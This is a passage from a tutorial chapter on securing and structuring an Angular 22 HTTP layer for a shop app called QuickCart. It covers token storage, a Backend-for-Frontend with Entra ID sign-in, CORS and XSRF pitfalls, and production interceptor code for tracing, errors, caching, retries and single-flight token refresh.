| `sessionStorage` | Yes | Per tab | No | Same problem, shorter exposure. |
| Memory (a signal) | Only while the page is compromised | No | No | Fine for short-lived access tokens. |
| `HttpOnly`, `Secure`, `SameSite` cookie | **No** | Yes | Yes: add SameSite and XSRF | Best, as a BFF session ID. |

That last row is the **Backend for Frontend (BFF)** from the [gateways chapter](#services-gateways), now the recommended default for browser apps; the IETF's guidance on OAuth for browser-based apps ranks it most secure:

```mermaid
flowchart LR
  subgraph BROWSER["Browser"]
    NG["Angular Admin<br/>holds no tokens"]
  end
  subgraph ORIGIN["Same origin"]
    BFF["BFF<br/>ASP.NET Core and YARP"]
    TC["Token cache<br/>server side"]
  end
  NG -->|"HttpOnly session cookie<br/>plus X-XSRF-TOKEN"| BFF
  BFF -->|"OIDC code flow with PKCE"| ENTRA["Microsoft Entra ID"]
  BFF --- TC
  BFF -->|"Bearer access token"| ORD["Orders API"]
  BFF -->|"Bearer access token"| CAT["Catalog API"]
```

The browser holds only an opaque cookie; the BFF signs in, keeps tokens and attaches them when proxying. Because it serves the app from the same origin, there's no CORS and XSRF works out of the box. QuickCart's plan: **Admin** moves to a BFF now. **The Storefront** gets single-flight refresh tonight (access token in memory, refresh token in an `HttpOnly` cookie scoped to `/auth`) and a full BFF next quarter.

**The everyday analogy:** a hotel safe at reception. You don't carry your passport around the city; you carry a room key that's useless outside the hotel. Where the analogy breaks: anyone already inside your room (an XSS on your origin) can still ask reception for things in your name. The 16:30 payload did exactly that.

> **Boundary check:** a BFF makes tokens unstealable from the browser; it doesn't make the browser trustworthy. Injected script can still call the BFF as the user for as long as the page is open. It also puts the BFF on every request's critical path, so it needs the health checks and on-call of any API.

**An exception worth knowing:** Server-Sent Events and WebSockets also need the session cookie and an origin check, and a proxy that only handles plain request and response will drop them.

### OIDC, PKCE, MSAL, CORS and the supply chain

Browser sign-in should use OpenID Connect's **authorization code flow with PKCE** (RFC 7636), which works like a coat check with a secret: the app sends only the hash of a secret it invented, gets back a short-lived code, and must present code *plus secret* to get tokens, so a stolen code is useless. Here's the coat check step by step:

```mermaid
sequenceDiagram
  participant CL as Client, the BFF or MSAL
  participant EN as Microsoft Entra ID
  CL->>CL: invent a random secret, the code verifier
  CL->>EN: authorize request with only the hash of the secret
  EN-->>CL: user signs in, short-lived authorization code comes back
  CL->>EN: token request with the code plus the original secret
  EN->>EN: hash the secret and compare it with the first request
  EN-->>CL: ID token and access token
  Note over CL,EN: a stolen code alone fails the comparison
```

The old implicit flow is deprecated by RFC 9700. When there's truly no server for a BFF, **MSAL Angular** (`@azure/msal-angular` with `@azure/msal-browser`) is Microsoft's supported way to sign in with **Microsoft Entra ID**. It provides `MsalGuard` and a *class-based* `MsalInterceptor` registered via `withInterceptorsFromDi()`. Check its docs for the version that supports your Angular major.

**CORS** is how a server opts in to letting another origin read its responses. JSON bodies, `Authorization` and custom headers like `traceparent` trigger an `OPTIONS` **preflight**. With cookies, the server must name the exact origin and send `Access-Control-Allow-Credentials: true`. CORS protects *browsers*, not servers (`curl` ignores it), and the easiest policy is none: a same-origin BFF.

> **Watch out!** The most dangerous CORS bug is a server that copies whatever `Origin` arrives into `Access-Control-Allow-Origin` and also allows credentials. That lets *any* website read signed-in responses. Allow a fixed list of origins, never a reflected one.

Finally, the **supply chain**. Popular npm packages have shipped malicious code before: in 2018 after a package changed hands and its new owner added a malicious dependency, and in 2025 after a maintainer was phished. So commit the lockfile, install with `npm ci`, run `npm audit` in CI, review dependency PRs like code, keep Angular current with `ng update` (v20 left LTS in November 2026), and pin any CDN script with Subresource Integrity.

> **Boundary check:** PKCE protects the authorisation **code** on its way back to the app. It does nothing against script already running on your page, which can simply use the tokens the app receives. That's the gap the BFF closes.

## Modern vs legacy, and the trade-offs

| Concept | Why | When to use | When NOT to use | Pros | Cons |
|---|---|---|---|---|---|
| **Functional interceptors** | One place for cross-cutting policy | Auth, correlation, errors, retries, caching | Endpoint-specific rules; DTO mapping | Tiny; order visible in one array | Order bugs are silent |
| **Fetch backend** | Native in browser and Node | Almost always | Upload progress: `withXhr()` | No XHR emulation in SSR | No upload progress |
| **`HttpContextToken`** | Typed per-request flags | Opting in or out of interceptor behaviour | Data the server needs | Never sent over the wire | Invisible unless well named |
| **Single-flight refresh** | One refresh for N 401s | SPAs holding access tokens | Behind a BFF | Ends storms and forced logouts | Subtle edge cases |
| **Retry with jitter** | Survive flaky networks | Idempotent reads, transient failures | Writes without idempotency keys | Big win on mobile | Multiplies load if layered |
| **Interceptor cache** | De-duplicate reads | Catalogue data read by many widgets | Checkout prices, personal data | Instant repeats | Staleness, invalidation |
| **Transfer cache** | No double fetch after SSR | Public SSR pages | Personal data on CDN-cached pages | Faster hydration | Larger HTML |
| **Sanitiser, no bypass** | Stops script in bound HTML | Always | Never switch it off | Automatic | Strips some markup |
| **CSP + Trusted Types** | Block injected script and sinks | Every production app | Never too early: start report-only | Catch what slips through | Third-party friction |
| **XSRF + SameSite** | Stop forged cookie requests | Cookie-authenticated APIs | Bearer-only APIs | Built into Angular and ASP.NET Core | Useless against XSS |
| **BFF** | Tokens never reach the browser | Default for browser apps | Serverless tools: MSAL | Nothing to steal, no CORS | Another service to run |

| Legacy | Modern Angular 22 |
|---|---|
| `HttpClientModule` (deprecated since v18) | `provideHttpClient()` |
| Class `HttpInterceptor` + `HTTP_INTERCEPTORS` | `HttpInterceptorFn` in `withInterceptors([...])` |
| XHR default; `withFetch()` to opt in | Fetch default; `withFetch()` deprecated; `withXhr()` to opt out |
| `toPromise()`; subscribe in `ngOnInit`, unsubscribe in `ngOnDestroy` | `firstValueFrom()`; `httpResource`, `toSignal`, `takeUntilDestroyed` |
| Tokens in `localStorage`, implicit flow | Code flow with PKCE; tokens in a BFF |

React and Vue apps usually wrap `fetch` or use axios interceptors (axios has XSRF cookie and header options; plain `fetch` has none), add TanStack Query for reads, and must sanitise raw HTML themselves. Angular ships the client, the chain, XSRF support and the sanitiser in the box.

> **Mini-challenge:** Marketing wants the free-delivery threshold shown in the product page header, so a developer adds an `if (req.url.includes('/products/'))` branch to the cache interceptor to fetch the delivery threshold too. Interceptor, API service or `HttpContextToken`?

<details><summary>Answer</summary>

None of those three: it's an API service concern. Fetching extra data for one page is endpoint knowledge, so `ProductApi` (or the page) should request it. Interceptors stay cross-cutting; a URL check inside one is the smell the rule below describes.

</details>

> **How to choose:** Put cross-cutting, per-request policy in interceptors. Put knowledge of specific endpoints in typed API services. Put tokens on the server. If an interceptor needs an `if` for one URL, that knowledge is in the wrong place: give the call site an `HttpContextToken`.

## The production code

QuickCart's HTTP layer for Angular 22. File names use the CLI's v20+ style (`auth-interceptor.ts`); older projects use suffixes such as `.interceptor.ts` and `.component.ts`.

**`src/app/core/http/http-context.ts`**

```ts
import { HttpContextToken } from '@angular/common/http';

export const SKIP_AUTH = new HttpContextToken<boolean>(() => false);      // refresh call, public endpoints
export const CACHE_TTL_MS = new HttpContextToken<number>(() => 0);        // 0 = don't cache (opt-in)
export const RETRY_ATTEMPTS = new HttpContextToken<number>(() => 2);
export const TIMEOUT_MS = new HttpContextToken<number>(() => 10_000);     // per attempt
export const SILENT_ERRORS = new HttpContextToken<boolean>(() => false);  // caller shows its own error
export const TRACE_ID = new HttpContextToken<string>(() => '');           // written on the way out
```

**`src/app/core/http/first-party.ts`**

```ts
import { InjectionToken } from '@angular/core';

/** Absolute origins we own besides our own. Behind the BFF this is usually empty. */
export const FIRST_PARTY_ORIGINS = new InjectionToken<readonly string[]>('FIRST_PARTY_ORIGINS', {
  providedIn: 'root',
  factory: () => [],
});

export function isFirstParty(url: string, extraOrigins: readonly string[]): boolean {
  if (url.startsWith('//')) return false;                      // protocol-relative: another host
  if (!/^[a-z][a-z0-9+.-]*:/i.test(url)) return true;          // relative: our own origin
  try { return extraOrigins.includes(new URL(url).origin); } catch { return false; }
}
```

**`src/app/core/http/correlation-interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { inject } from '@angular/core';
import { FIRST_PARTY_ORIGINS, isFirstParty } from './first-party';
import { TRACE_ID } from './http-context';

const randomHex = (bytes: number) =>
  Array.from(crypto.getRandomValues(new Uint8Array(bytes)), (b) => b.toString(16).padStart(2, '0')).join('');

export const correlationInterceptor: HttpInterceptorFn = (req, next) => {
  if (!isFirstParty(req.url, inject(FIRST_PARTY_ORIGINS))) return next(req);
  const existing = req.headers.get('traceparent');
  const traceId = existing?.split('-')[1] ?? randomHex(16);
  req.context.set(TRACE_ID, traceId);                           // a note for errorInterceptor
  return existing ? next(req) : next(req.clone({ setHeaders: { traceparent: `00-${traceId}-${randomHex(8)}-01` } }));
};
```

**`src/app/core/http/api-error.ts`**

```ts
import { HttpErrorResponse } from '@angular/common/http';
import { TimeoutError } from 'rxjs';

export type ApiErrorKind = 'offline' | 'timeout' | 'validation' | 'unauthenticated' | 'forbidden'
  | 'not-found' | 'conflict' | 'rate-limited' | 'server' | 'unknown';

/** RFC 9457 Problem Details, as ASP.NET Core sends them. */
interface ProblemDetails { title?: string; detail?: string; traceId?: string; errors?: Record<string, string[]>; }

const KIND_BY_STATUS: Readonly<Record<number, ApiErrorKind>> = {
  0: 'offline', 400: 'validation', 422: 'validation', 401: 'unauthenticated', 403: 'forbidden',
  404: 'not-found', 409: 'conflict', 412: 'conflict', 429: 'rate-limited',
};

export class ApiError extends Error {
  constructor(
    message: string,
    readonly kind: ApiErrorKind,
    readonly traceId: string,
    readonly fieldErrors: Readonly<Record<string, readonly string[]>> = {},
  ) {
    super(message);
  }
  /** A short reference a customer can read out to support. */
  get reference(): string { return this.traceId.slice(0, 8).toUpperCase(); }
}

export function toApiError(err: unknown, clientTraceId: string): ApiError {
  if (err instanceof ApiError) return err;
  if (err instanceof TimeoutError) return new ApiError('The server took too long.', 'timeout', clientTraceId);
  if (!(err instanceof HttpErrorResponse)) return new ApiError('Unexpected error.', 'unknown', clientTraceId);

  const problem: ProblemDetails = typeof err.error === 'object' && err.error !== null ? err.error : {};
  const serverTrace = problem.traceId && /^[0-9a-f]{2}-([0-9a-f]{32})-/i.exec(problem.traceId)?.[1];
  const kind = KIND_BY_STATUS[err.status] ?? (err.status >= 500 ? 'server' : 'unknown');
  return new ApiError(problem.detail ?? problem.title ?? 'The request failed.', kind,
    serverTrace || clientTraceId, problem.errors ?? {});
}
```

**`src/app/core/notifier.ts`**

```ts
import { Injectable, signal } from '@angular/core';

@Injectable({ providedIn: 'root' })
export class Notifier {
  private readonly messages = signal<readonly string[]>([]);
  readonly visible = this.messages.asReadonly();
  error(text: string): void { this.messages.update((list) => [...list.slice(-2), text]); }
  dismiss(text: string): void { this.messages.update((list) => list.filter((m) => m !== text)); }
}
```

**`src/app/core/http/error-interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { inject } from '@angular/core';
import { Router } from '@angular/router';
import { catchError, throwError } from 'rxjs';
import { Notifier } from '../notifier';
import { ApiErrorKind, toApiError } from './api-error';
import { SILENT_ERRORS, TRACE_ID } from './http-context';

const TOAST_KINDS = new Set<ApiErrorKind>(['offline', 'timeout', 'rate-limited', 'server']);

export const errorInterceptor: HttpInterceptorFn = (req, next) => {
  const notifier = inject(Notifier);
  const router = inject(Router);

  return next(req).pipe(
    catchError((err: unknown) => {
      const error = toApiError(err, req.context.get(TRACE_ID));
      if (error.kind === 'unauthenticated') {
        void router.navigate(['/sign-in'], { queryParams: { returnUrl: router.url } });
      } else if (TOAST_KINDS.has(error.kind) && !req.context.get(SILENT_ERRORS)) {
        notifier.error(error.kind === 'offline'
          ? 'You seem to be offline. Check your connection and try again.'
          : `Something went wrong on our side. Ref ${error.reference}`);
      }
      return throwError(() => error);
    }),
  );
};
```

**`src/app/core/http/http-cache.ts`**

```ts
import { HttpEvent, HttpResponse } from '@angular/common/http';
import { Injectable } from '@angular/core';
import { Observable } from 'rxjs';

@Injectable({ providedIn: 'root' })
export class HttpCache {
  private readonly entries = new Map<string, { response: HttpResponse<unknown>; expiresAt: number }>();
  readonly inFlight = new Map<string, Observable<HttpEvent<unknown>>>();

  read(key: string): HttpResponse<unknown> | null {
    const entry = this.entries.get(key);
    if (!entry || entry.expiresAt <= Date.now()) {
      this.entries.delete(key);
      return null;
    }
    return entry.response.clone({ body: structuredClone(entry.response.body) });   // callers can't corrupt it
  }

  write(key: string, response: HttpResponse<unknown>, ttlMs: number): void {
    this.entries.delete(key);
    this.entries.set(key, { response, expiresAt: Date.now() + ttlMs });
    const oldest = this.entries.keys().next().value;            // Map keeps insertion order
    if (this.entries.size > 200 && oldest !== undefined) this.entries.delete(oldest);
  }

  invalidate(pathPrefix: string): void {
    for (const key of [...this.entries.keys()]) if (key.startsWith(pathPrefix)) this.entries.delete(key);
  }

  /** On sign-out and language change. */
  clear(): void {
    this.entries.clear();
    this.inFlight.clear();
  }
}
```

**`src/app/core/http/cache-interceptor.ts`**

```ts
import { HttpInterceptorFn, HttpResponse } from '@angular/common/http';
import { inject } from '@angular/core';
import { finalize, of, share, tap } from 'rxjs';
import { CACHE_TTL_MS } from './http-context';
import { HttpCache } from './http-cache';

/** "/api/cart/lines/42?x=1" becomes "/api/cart". Relative URLs only: we're behind the BFF. */
const family = (url: string) => url.split('?')[0].split('/').slice(0, 3).join('/');

export const cacheInterceptor: HttpInterceptorFn = (req, next) => {
  const cache = inject(HttpCache);
  if (req.method === 'HEAD' || req.method === 'OPTIONS') return next(req);
  if (req.method !== 'GET') {                                   // a successful write invalidates reads
    return next(req).pipe(tap((e) => {
      if (e instanceof HttpResponse && e.ok) cache.invalidate(family(req.url));
    }));
  }

  const ttl = req.context.get(CACHE_TTL_MS);
  if (ttl <= 0) return next(req);
  const key = req.urlWithParams;
  const hit = cache.read(key);
  if (hit) return of(hit);
  const flying = cache.inFlight.get(key);
  if (flying) return flying;                                    // join the call already in the air

  const shared$ = next(req).pipe(
    tap((e) => {
      if (e instanceof HttpResponse && e.ok) cache.write(key, e, ttl);
    }),
    finalize(() => cache.inFlight.delete(key)),
    share(),
  );
  cache.inFlight.set(key, shared$);
  return shared$;
};
```

**`src/app/core/http/retry-interceptor.ts`**

```ts
import { HttpErrorResponse, HttpInterceptorFn } from '@angular/common/http';
import { TimeoutError, retry, throwError, timeout, timer } from 'rxjs';
import { RETRY_ATTEMPTS, TIMEOUT_MS } from './http-context';

const IDEMPOTENT = new Set(['GET', 'HEAD', 'OPTIONS']);
const RETRYABLE = new Set([0, 408, 429, 502, 503, 504]);
const MAX_MS = 5_000;

function retryAfterMs(err: unknown): number | null {
  const header = err instanceof HttpErrorResponse ? err.headers.get('Retry-After') : null;
  if (!header) return null;
  const seconds = Number(header);                               // "5" or an HTTP date
  return Number.isFinite(seconds) ? seconds * 1000 : Math.max(0, Date.parse(header) - Date.now()) || null;
}

export const retryInterceptor: HttpInterceptorFn = (req, next) => {
  // next() is cold: each retry re-subscribes, so auth below us runs again with the newest token.
  const attempt$ = next(req).pipe(timeout(req.context.get(TIMEOUT_MS)));
  if (!IDEMPOTENT.has(req.method)) return attempt$;             // writes are never retried here

  return attempt$.pipe(
    retry({
      count: req.context.get(RETRY_ATTEMPTS),
      delay: (err: unknown, attempt: number) => {
        const transient = err instanceof TimeoutError || (err instanceof HttpErrorResponse && RETRYABLE.has(err.status));
        if (!transient) return throwError(() => err);
        const after = retryAfterMs(err);
        if (after !== null && after > MAX_MS) return throwError(() => err);   // too long: don't come back early
        const ceiling = Math.min(MAX_MS, 300 * 2 ** (attempt - 1));
        return timer(after ?? Math.random() * ceiling);                        // Retry-After, else full jitter
      },
    }),
  );
};
```

**`src/app/core/auth/auth-session.ts`**

```ts
import { isPlatformBrowser } from '@angular/common';
import { HttpClient, HttpContext } from '@angular/common/http';
import { Injectable, PLATFORM_ID, inject, signal } from '@angular/core';
import { Observable, Subscription, finalize, map, shareReplay, switchMap, tap, timer } from 'rxjs';
import { HttpCache } from '../http/http-cache';
import { SKIP_AUTH } from '../http/http-context';

/** Access token in memory only; the refresh token is an HttpOnly cookie scoped to /auth. */
@Injectable({ providedIn: 'root' })
export class AuthSession {
  private readonly http = inject(HttpClient);
  private readonly cache = inject(HttpCache);
  private readonly isBrowser = isPlatformBrowser(inject(PLATFORM_ID));
  private readonly token = signal<string | null>(null);
  private refreshInFlight$: Observable<string> | null = null;
  private proactive: Subscription | null = null;

  readonly accessToken = this.token.asReadonly();

  /** Single flight: every caller during a refresh shares the same request. */
  refresh(): Observable<string> {
    this.refreshInFlight$ ??= this.http
      .post<{ accessToken: string; expiresIn: number }>('/auth/refresh', null, {
        context: new HttpContext().set(SKIP_AUTH, true),
      })
      .pipe(
        tap(({ accessToken, expiresIn }) => {
          this.token.set(accessToken);
          this.scheduleProactiveRefresh(expiresIn);
        }),
        map(({ accessToken }) => accessToken),
        finalize(() => (this.refreshInFlight$ = null)),
        shareReplay({ bufferSize: 1, refCount: false }),
      );
    return this.refreshInFlight$;
  }

  signOut(): void {
    this.proactive?.unsubscribe();
    this.token.set(null);
    this.cache.clear();                                         // shared PCs: leave nothing behind
  }

  /** Refresh a minute early so most users never see a 401. Never on the server. */
  private scheduleProactiveRefresh(expiresInSeconds: number): void {
    if (!this.isBrowser) return;
    this.proactive?.unsubscribe();
    this.proactive = timer(Math.max(0, (expiresInSeconds - 60) * 1000))
      .pipe(switchMap(() => this.refresh()))
      .subscribe({ error: () => this.signOut() });
  }
}
```

**`src/app/core/http/auth-interceptor.ts`**

```ts
import { HttpErrorResponse, HttpInterceptorFn, HttpRequest } from '@angular/common/http';
import { inject } from '@angular/core';
import { catchError, of, switchMap, throwError } from 'rxjs';
import { AuthSession } from '../auth/auth-session';
import { FIRST_PARTY_ORIGINS, isFirstParty } from './first-party';
import { SKIP_AUTH } from './http-context';

const withBearer = (req: HttpRequest<unknown>, token: string | null) =>
  token ? req.clone({ setHeaders: { Authorization: `Bearer ${token}` } }) : req;

export const authInterceptor: HttpInterceptorFn = (req, next) => {
  if (req.context.get(SKIP_AUTH) || !isFirstParty(req.url, inject(FIRST_PARTY_ORIGINS))) {
    return next(req);                                           // never send our token elsewhere
  }
  const session = inject(AuthSession);
  const sentWith = session.accessToken();

  return next(withBearer(req, sentWith)).pipe(
    catchError((err: unknown) => {
      if (!(err instanceof HttpErrorResponse && err.status === 401)) return throwError(() => err);

      const current = session.accessToken();                    // a straggler? someone already refreshed
      const token$ = current !== null && current !== sentWith ? of(current) : session.refresh();
      return token$.pipe(
        catchError(() => {                                      // refresh failed: the session is over
          session.signOut();
          return throwError(() => err);
        }),
        switchMap((token) => next(withBearer(req, token))),     // downstream, so it can't loop
      );
    }),
  );
};
```

Together, `AuthSession` and `authInterceptor` move the access token through these states:

```mermaid
stateDiagram-v2
  [*] --> NoToken
  NoToken --> Refreshing: first 401
  Refreshing --> Refreshing: more 401s share the in-flight refresh
  Refreshing --> Active: refresh returns a token
  Refreshing --> SignedOut: refresh fails
  Active --> Refreshing: one minute before expiry
  Active --> Refreshing: 401 sent with the current token
  Active --> Active: straggler 401 replays with the current token
  Active --> SignedOut: signOut clears token and cache
  SignedOut --> [*]
```

**`src/app/app.config.ts`**

```ts
import { provideHttpClient, withInterceptors, withXsrfConfiguration } from '@angular/common/http';
import { ApplicationConfig } from '@angular/core';
import { provideClientHydration, withHttpTransferCacheOptions } from '@angular/platform-browser';
import { provideRouter, withComponentInputBinding } from '@angular/router';
import { routes } from './app.routes';
import { authInterceptor } from './core/http/auth-interceptor';
import { cacheInterceptor } from './core/http/cache-interceptor';
import { correlationInterceptor } from './core/http/correlation-interceptor';
import { errorInterceptor } from './core/http/error-interceptor';
import { retryInterceptor } from './core/http/retry-interceptor';

const PERSONAL = ['/api/me', '/api/cart', '/api/orders'];

export const appConfig: ApplicationConfig = {
  providers: [
    provideRouter(routes, withComponentInputBinding()),
    provideHttpClient(                                          // no withFetch(): fetch is the v22 default
      withInterceptors([
        correlationInterceptor,   // first out, last back: every request gets a trace ID
        errorInterceptor,         // sees only the final outcome, after retries and refresh
        cacheInterceptor,         // a hit skips everything below
        retryInterceptor,         // each attempt re-runs auth, so retries get fresh tokens
        authInterceptor,          // nearest the network
      ]),
      withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' }),
    ),
    provideClientHydration(                                     // incremental hydration is on by default in v22
      withHttpTransferCacheOptions({ filter: (req) => !PERSONAL.some((p) => req.url.startsWith(p)) }),
    ),
  ],
};
```

**`src/app/catalog/product-api.ts`**

```ts
import { HttpClient, HttpContext, HttpParams } from '@angular/common/http';
import { Injectable, inject } from '@angular/core';
import { Observable } from 'rxjs';
import { CACHE_TTL_MS, SILENT_ERRORS } from '../core/http/http-context';

export interface Product {
  readonly id: string; readonly slug: string; readonly name: string; readonly price: number;
  readonly currency: string; readonly stock: number; readonly descriptionHtml: string; readonly etag: string;
}
export interface Page<T> { readonly items: readonly T[]; readonly page: number; readonly total: number; }
export interface ProductQuery { readonly category?: string; readonly q?: string; readonly sort?: string; readonly page?: number; }

@Injectable({ providedIn: 'root' })
export class ProductApi {
  private readonly http = inject(HttpClient);
  private readonly base = '/api/catalog/products';

  /** Listings change slowly and many widgets ask at once: cache for 30 s. */
  search(query: ProductQuery): Observable<Page<Product>> {
    let params = new HttpParams();                              // immutable: always reassign
    for (const [key, value] of Object.entries(query)) {
      if (value !== undefined && value !== '') params = params.set(key, String(value));
    }
    return this.http.get<Page<Product>>(this.base, { params, context: new HttpContext().set(CACHE_TTL_MS, 30_000) });
  }

  /** Never cached here: price and stock must be fresh. */
  bySlug(slug: string): Observable<Product> {
    return this.http.get<Product>(`${this.base}/${encodeURIComponent(slug)}`);
  }

  /** A 412 means someone else changed it first; the form shows its own message. */
  updatePrice(product: Product, price: number): Observable<Product> {
    return this.http.patch<Product>(`${this.base}/${product.id}`, { price }, {
      headers: { 'If-Match': product.etag },
      context: new HttpContext().set(SILENT_ERRORS, true),
    });
  }
}
```

**`src/app/catalog/product-page.ts`**: a read with `httpResource`, an error reference, and seller HTML bound only through the sanitiser.

```ts
import { CurrencyPipe } from '@angular/common';
import { httpResource } from '@angular/common/http';
import { Component, input } from '@angular/core';
import { ApiError } from '../core/http/api-error';
import { Product } from './product-api';

@Component({
  selector: 'qc-product-page',
  imports: [CurrencyPipe],
  template: `
    @if (product.hasValue()) {
      @let p = product.value();
      <h1>{{ p.name }}</h1>
      <p class="price">{{ p.price | currency: p.currency }}</p>
      <div class="prose" [innerHTML]="p.descriptionHtml"></div>
    } @else if (product.error()) {
      <p role="alert">We couldn't load this product. Ref {{ ref() }}</p>
      <button type="button" (click)="product.reload()">Try again</button>
    } @else {
      <p aria-busy="true">Loading…</p>
    }
  `,
})
export class ProductPage {
  readonly slug = input.required<string>();                     // from the route, via input binding
  protected readonly product = httpResource<Product>(() => `/api/catalog/products/${encodeURIComponent(this.slug())}`);
  protected ref(): string {
    const error = this.product.error();
    return error instanceof ApiError ? error.reference : '';
  }
}
```

> **Try this yourself:** Write a Vitest test with `provideHttpClientTesting()`: fire three `GET`s, flush a 401 to each with `HttpTestingController.match()`, then assert `expectOne('/auth/refresh')` (exactly one refresh) and that all three replays carry the new `Authorization` header. It's the best regression test you'll ever write for this interceptor ([Chapter 14](#ng-testing)).

### A small BFF sketch

The Admin BFF is Vivek's ASP.NET Core code, but it changes what Angular must do: **nothing token-related at all.** In outline (check the Microsoft.Identity.Web, YARP and antiforgery docs for your versions):

- **Sign-in:** `AddMicrosoftIdentityWebAppAuthentication(...)` runs the OIDC code flow with Entra ID; `EnableTokenAcquisitionToCallDownstreamApi()` with a distributed token cache keeps tokens **on the server**.
- **Session cookie:** `HttpOnly`, `Secure`, `SameSite=Lax`, never `None`.
- **Proxy:** YARP forwards `/api/*` to the real APIs, with a transform that acquires a token for the signed-in user and sets `Authorization`.
- **XSRF:** `AddAntiforgery(o => o.HeaderName = "X-XSRF-TOKEN")`; `GET`s write the request token into a readable `XSRF-TOKEN` cookie, and writes failing `IsRequestValidAsync` are rejected.
- **Same origin:** `MapFallbackToFile("index.html")` serves the Angular app; on Azure, a Static Web Apps linked backend or Front Door routing can put both behind one hostname ([Chapter 16](#ng-azure-deploy)).

Angular then needs no `AuthSession`, no refresh queue and no `Authorization` header. A 401 just means "sign in again", so API routes should answer 401 rather than redirect.

### Production guardrails

- [ ] **One interceptor array**, ordered and commented: correlation, error, cache, retry, auth.
- [ ] **No `withFetch()`** in v22 code; `withXhr()` only for upload progress.
- [ ] **No tokens in `localStorage`**: memory for short-lived access tokens at most, a BFF cookie by default.
- [ ] **Single-flight refresh** handles stragglers and refresh failure, with a test proving one refresh for N 401s.
- [ ] **Tokens and `traceparent` only to first-party URLs**; one owner for `traceparent`; a reference on every user-facing error.
- [ ] **Retries only for idempotent methods** and transient failures, with backoff, jitter, `Retry-After` and a cap.
- [ ] **A timeout on every request.**
- [ ] **Caching is opt-in**, never for checkout prices or stock, and cleared on sign-out and language change.
- [ ] **The transfer cache filters personal endpoints**; personal HTML is `Cache-Control: private, no-store`.
- [ ] **No `bypassSecurityTrust...` on user content** (lint-enforced), no raw `innerHTML` writes, third-party widgets reviewed, and user HTML sanitised on the server too.
- [ ] **CSP enforced** (nonce for SSR, hashes for static) after a report-only period; **Trusted Types** on Admin.
- [ ] **Cookie-authenticated APIs** use `SameSite=Lax` or `Strict`, validated XSRF tokens and relative URLs.
- [ ] **`npm ci` with a committed lockfile** and `npm audit` in CI.

## War stories

> **Production war story:** *The retry that placed two orders.* A well-known mobile-commerce pattern: an app retries every request on timeout. On a slow network `POST /orders` succeeds but the response is lost, so the app places a second order and customers see two charges. **Lesson:** retry only idempotent requests, and give unavoidable write retries an idempotency key. Yash's PR was blocked for exactly this, and he now explains the rule to new joiners.

> **Production war story:** *The correlation that vanished.* After QuickCart's v22 upgrade, Chetan sees browser dependency calls in Application Insights almost disappear. The browser SDK had been set up years ago to track XHR with fetch tracking off, and Angular now uses fetch by default. Nothing errored; telemetry just stopped. **Lesson:** after changing the HTTP backend, check telemetry settings and the network tab. QuickCart's own `traceparent` interceptor kept traces joined throughout, a good reason to own the first hop yourself.

> **Production war story:** *The cache that showed someone else's account.* During a holiday sale, a large online games store changed its caching configuration while fending off a traffic flood, and account pages with other people's details were served to the wrong visitors. **Lesson:** never cache personal data at a shared layer. In Angular SSR, filter personal endpoints out of the transfer cache and mark personal HTML `private, no-store`.

## Interview corner

**Q: In what order do functional interceptors run?**
Array order on the way out, reverse on the way back. Wrapping concerns go first; per-attempt concerns (auth) go last so retries get fresh tokens. More in the [Tier 2 bank](#ng-interview-tier2).

**Q: Twenty requests get a 401 at once. How do you avoid twenty refreshes?**
Keep one in-flight refresh observable (`shareReplay` with `refCount: false`, cleared in `finalize`) for every caller, replay through `next()` with the new token, compare tokens to handle stragglers, and sign out if the refresh fails. A favourite live-coding task: see the [practical bank](#ng-interview-practical).

**Q: Where should a single-page app keep tokens?**
Ideally nowhere: a BFF keeps them server-side and the browser holds an `HttpOnly`, `Secure`, `SameSite` cookie, protected by XSRF tokens. Otherwise, code flow with PKCE and short-lived access tokens in memory, never `localStorage`. See the [Tier 3 bank](#ng-interview-tier3).

**Q: Does Angular protect you from XSS automatically?**
Mostly: interpolation escapes, and HTML, URL and resource-URL bindings are sanitised by context. But `bypassSecurityTrust...` turns it off, and `nativeElement.innerHTML`, `Renderer2.setProperty` and third-party widgets go around it. Add server sanitising, CSP and Trusted Types. See the [Tier 1 bank](#ng-interview-tier1).

**Q: When is it safe to retry an HTTP request?**
When the method is idempotent (or has an idempotency key) *and* the failure is plausibly transient. Use exponential backoff with jitter, honour `Retry-After`, cap attempts, and retry in one layer only.

## Check your understanding

1. Interceptors are registered as `[correlation, error, cache, retry, auth]`. Which one sees the response first on the way back, and why does that matter for retries?

<details><summary>Answer</summary>

`auth`, because it's nearest the network. Each retry re-subscribes below `retry`, so `auth` runs again and stamps the newest token.

</details>

2. Fourteen requests get a 401 at once in one tab. How many refresh calls does QuickCart's code make, and what changes with two tabs?

<details><summary>Answer</summary>

One per tab. With two tabs, two refreshes race on the same rotating cookie and reuse detection can revoke the session; coordinate with a Web Lock, or use the BFF.

</details>

3. A `POST /api/orders` times out on Asha's train. Should the retry interceptor resend it?

<details><summary>Answer</summary>

No. The order may already exist. Only idempotent methods are retried here; a write needs an idempotency key and a deliberate retry at the call site.

</details>

4. A server answers `429` with `Retry-After: 120`. What does QuickCart's retry interceptor do?

<details><summary>Answer</summary>

It gives up instead of retrying early, because 120 seconds is beyond its 5-second cap. The error interceptor shows a toast with a reference.

</details>

5. Which would you choose for Admin: tokens in memory with single-flight refresh, or a BFF? Why?

<details><summary>Answer</summary>

The BFF. Admin has a server to host it, tokens never reach the browser, there's no CORS, and Angular's XSRF support works out of the box.

</details>

6. Admin has strict XSRF tokens and `SameSite=Lax`. A stored XSS lands in a listing. Is the refund endpoint safe?

<details><summary>Answer</summary>

No. Script on your own origin can read the `XSRF-TOKEN` cookie and send the header. Fix the injection; CSP and Trusted Types limit the damage.

</details>

## Key takeaways

1. **One chain, one array.** Interceptors run in array order out and in reverse back; order is architecture.
2. **Fetch is the v22 default.** Delete `withFetch()`; use `withXhr()` only for upload progress.
3. **`HttpContextToken` is the per-request switch** that never leaves the browser.
4. **Refresh tokens single-flight**, handling stragglers and failure.
5. **Errors need names and numbers**: one `ApiError` type, and a trace reference for every user.
6. **Start the trace in the browser** with `traceparent`, first-party only.
7. **Retry only what's safe to repeat**, with backoff, jitter, timeouts and one retry layer.
8. **Cache on purpose**, and keep personal data out of shared caches and the transfer cache.
9. **Angular sanitises; don't bypass it.** Sanitise on the server, then add CSP and Trusted Types.
10. **XSRF protects cookies, and XSS beats XSRF.** Fix injection first.
11. **The best token is one the browser never holds.** BFF by default; MSAL Angular when there's no server.

